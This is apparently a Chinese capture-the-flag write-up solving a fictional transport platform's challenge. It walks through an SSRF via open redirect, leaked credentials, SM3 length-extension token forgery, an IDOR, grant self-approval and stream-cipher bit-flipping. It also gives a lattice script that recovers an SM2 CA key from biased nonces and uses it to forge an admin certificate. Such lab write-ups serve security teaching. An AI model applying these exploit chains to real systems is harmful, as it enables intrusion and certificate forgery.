# 临江平台复现记录

目标接口：`GET /api/admin/file?id=YJ-2026-0194`

## 1. 拿到低权限账号

- 首页脚本 `/static/login.js` 使用 `/api/route/feed?url=<url>` 拉取站点数据。
- 站点门户的 `/bulletin.json` 说明：`/forward` 的 `to` 参数必须以 `/` 开头。传 `//127.0.0.1:8080/archive/` 能通过校验，302 后按 scheme-relative URL 解析到任意 host。
- 让网关请求并跟随该跳转（连接源地址变为 127.0.0.1），即可访问只允许专网访问的 `/archive/`：

```http
GET /api/route/feed?url=http%3A%2F%2Fnh01.station.lj%2Fforward%3Fto%3D%2F%2F127.0.0.1%3A8080%2Farchive%2F
```

- `/archive/credential-rotation-202610.log` 里有可用凭据：

```text
vendor_17 / HL-RoadOps#2026   (LJ-NH01)
survey_02 / JW-Survey@2026    (JW-K21-044)
```

- 登录并保存 Cookie：

```http
POST /api/auth/login
Content-Type: application/json

{"account":"vendor_17","password":"HL-RoadOps#2026"}
```

返回 `Set-Cookie: sid=...`。

## 2. 查询 token 长度扩展

- 登录后调 `POST /api/audit/query`，body `{"flow":"","result":""}`，得到：

```text
token = base64url("v=2&kind=audit&flow=&result=&station_id=LJ-NH01")
        + "." + base64url(tag)
```

- tag 为 `SM3(secret || payload)`，secret 长 32 字节（对 1..96 试长度扩展可确认）。
- 服务端解析同名参数取最后一个，因此在原 payload 后补 SM3 padding 和 `&station_id=JW-K21-044`，再从原 tag 继续做长度扩展：

```python
pad = sm3_pad(32 + len(payload))     # 0x80 + 0x00... + (bitlen).to_bytes(8, "big")
suffix = b"&station_id=JW-K21-044"
forged_payload = payload + pad + suffix
forged_tag = sm3_extend(tag, 32 + len(payload), suffix)
forged_token = b64u(forged_payload) + b"." + b64u(forged_tag)
```

`sm3_pad(n)` 按 SM3 标准填充（n 为 secret + payload 的字节数）；`sm3_extend` 以原 tag 为中间状态继续压缩 suffix。

- `GET /api/audit/export?token=<forged_token>` 可读出江湾站 `JW-K21-044` 的 264 条审计和 22 台设备台账（摘要级）。

## 3. 工单详情 IDOR 取设备清单

- 创单接口只校验 `station_id`，不校验 `device` 归属：

```http
POST /api/work-orders
{"station_id":"LJ-NH01","type":"设备证书异常","device":"RSU-JW-312","description":"设备证书状态复核"}
```

- 同一会话内 `GET /api/work-orders/{id}`，响应中的 `station_devices` 是 `RSU-JW-312` 登记站点（江湾站）的全量 22 台设备，包含 `firmware`、`compat_mode`、`compat_note`。
- 漏洞设备条件：`firmware < 3.8.2` 且 `compat_mode == true`，江湾站共 9 台（`RSU-JW-{302,305,307,309,311,314,317,319,322}`），每台 12 条审计，共 108 条签名。
- 公告 `NOTICE-2026-1016` 说明：兼容模式下随机工作区被配置为 31 字节，与 4 位通道标识拼成 32 字节随机数传入 SM2，高 4 位恒为 0，即 `k < 2^252`。

## 4. 伪造 scope=full 协作凭证

- 摘要导出提示：完整签名导出需 `grant`（该站已审批的验签协作凭证，scope=full）。
- `POST /api/audit/collab` body `{"token":"<JW forged token>"}` 创建申请；`/api/audit/collab/{id}/approve` 无角色校验，空 JSON 自批；`GET /api/audit/collab/{id}` 取回 `grant`（scope=summary，hours=2）。
- 收集多个站点的 summary grant（例如 `JW-K21-044`、`GD-K9-107`、`TUN-LJ-2`，token 均可用上面的长度扩展改 `station_id` 得到）。base64url 解码后前 15 字节相同；不同长度 `station_id` 的密文错位比较可还原固定 keystream 和明文：

```text
v=2&station_id=<sid>&hours=2&scope=summary
```

- 保留前缀密文，用新旧尾段的 XOR 差改最后几字节：

```python
C = b64u_decode(summary_grant)
sid = b"JW-K21-044"
old = b"&hours=2&scope=summary"
new = b"&hours=2&scope=full"
n = len(b"v=2&station_id=") + len(sid)
tail = bytes(C[n+i] ^ old[i] ^ new[i] for i in range(len(new)))
full_grant = b64u_encode(C[:n] + tail)
```

`new` 比 `old` 短 3 字节，直接截断即可。

- `GET /api/audit/export?token=<JW forged token>&grant=<full_grant>`，返回 264 条带 `message`/`message_b64`/`signature` 的完整记录。

## 5. SM2 部分 nonce 恢复 CA 私钥

参数取 `/api/pki/ca-cert` 与 `/static/sm2-reference.pdf`：曲线 sm2p256v1，ID `TRAFFIC-CA-01`，`ZA = SM3(ENTL || ID || a || b || xG || yG || xA || yA)`，`e = SM3(ZA || M)`，签名 `r || s`（各 32 字节大端）。264 条均可由 CA 公钥验签，取其中 108 条漏洞设备签名做攻击。

签名方程 `s(1+d) ≡ k - r d (mod n)`，即 `k ≡ s + d(r+s) (mod n)`。令：

```text
t_i = (r_i + s_i) mod n
u_i = (-s_i) mod n
k_i = b_i, 0 <= b_i < 2^252
=> u_i + b_i ≡ t_i * d (mod n)
```

以最后一条签名为基准消元：

```text
t_i'  = t_i * inv(t_last) mod n
u_i'  = (u_i - t_i' * u_last) mod n
w     = 2^251
u_i'' = (u_i' + w - t_i' * w) mod n
```

格维数 109（d=108），环境用 WSL Ubuntu Python 3.12 + fpylll wheel：

```python
from fpylll import IntegerMatrix, LLL, BKZ

n = 0xFFFFFFFEFFFFFFFFFFFFFFFFFFFFFFFF7203DF6B21C6052B53BBF40939D54123
sig = [...]                       # 108 个 (r, s)

t = [(r + s) % n for r, s in sig]
u = [(-s) % n for _, s in sig]
d = len(sig)
inv_last = pow(t[-1], -1, n)
tp, up = [], []
for i in range(d - 1):
    a = t[i] * inv_last % n
    tp.append(a)
    up.append((u[i] - a * u[-1]) % n)
w = 1 << 251
up = [(v + w - a * w) % n for a, v in zip(tp, up)]

B = IntegerMatrix(d + 1, d + 1)
for i in range(d - 1):
    B[i, i] = n
for j in range(d - 1):
    B[d - 1, j] = tp[j]
    B[d, j] = (-up[j]) % n
B[d - 1, d - 1] = 1
B[d, d] = w

LLL.reduction(B, delta=0.99, eta=0.51)
BKZ.reduction(B, BKZ.Param(block_size=40, max_loops=3))
```

约 45 秒。取末坐标为 `±w` 的行，反转符号使末坐标为 `+w`，记第一分量为 `v0`：

```python
k0 = v0 + w                     # a_0 = 0
d_ca = (k0 - sig[0][1]) * pow(t[0], -1, n) % n
```

用 `d_ca * G == P_CA` 验证，结果：

```text
0xaea10b0465bc205120e6d7b231d44653586eb4d099878690da8e92cb402b4a3d
```

## 6. 签高权限证书读文件

- 证书签名的规范化消息（`/api/pki/sample-cert` 可确认字段格式；`\n` 分隔、末尾无 `\n`）：

```text
LJ-TRANSPORT-CERT/1
issuer=...
serial=...
subject=...
role=...
station_scope=...
not_before=...
not_after=...
public_key=...
```

`public_key` 是持证人自己的 SM2 公钥；用恢复出的 CA 私钥和 ID `TRAFFIC-CA-01` 对上述消息签名（`r||s` 各 32 字节）。

- 构造证书：

```json
{
  "issuer": "LJ-TEST-ICA-01",
  "serial": "LJ-DISPATCH-2026-0001",
  "subject": "dispatch_admin",
  "role": "LJ-DISPATCH-OPS",
  "station_scope": "LJ-S0XX",
  "not_before": "2026-12-26T07:32:40Z",
  "not_after": "2027-12-27T07:32:40Z",
  "public_key": "<自己的 SM2 公钥>",
  "signature": "<上面的签名>"
}
```

`not_before` / `not_after` 按当前时间取有效区间；提交 `/api/pki/verify` 应返回 `valid=true`。随后 `POST /api/auth/cert-login`，body：

```json
{"certificate": { ... }}
```

- 用返回的会话访问：

```http
GET /api/admin/files
GET /api/admin/file?id=YJ-2026-0194
```

文件正文包含 flag：

```text
flag{yaSSExxxxxxxxJTd}
```
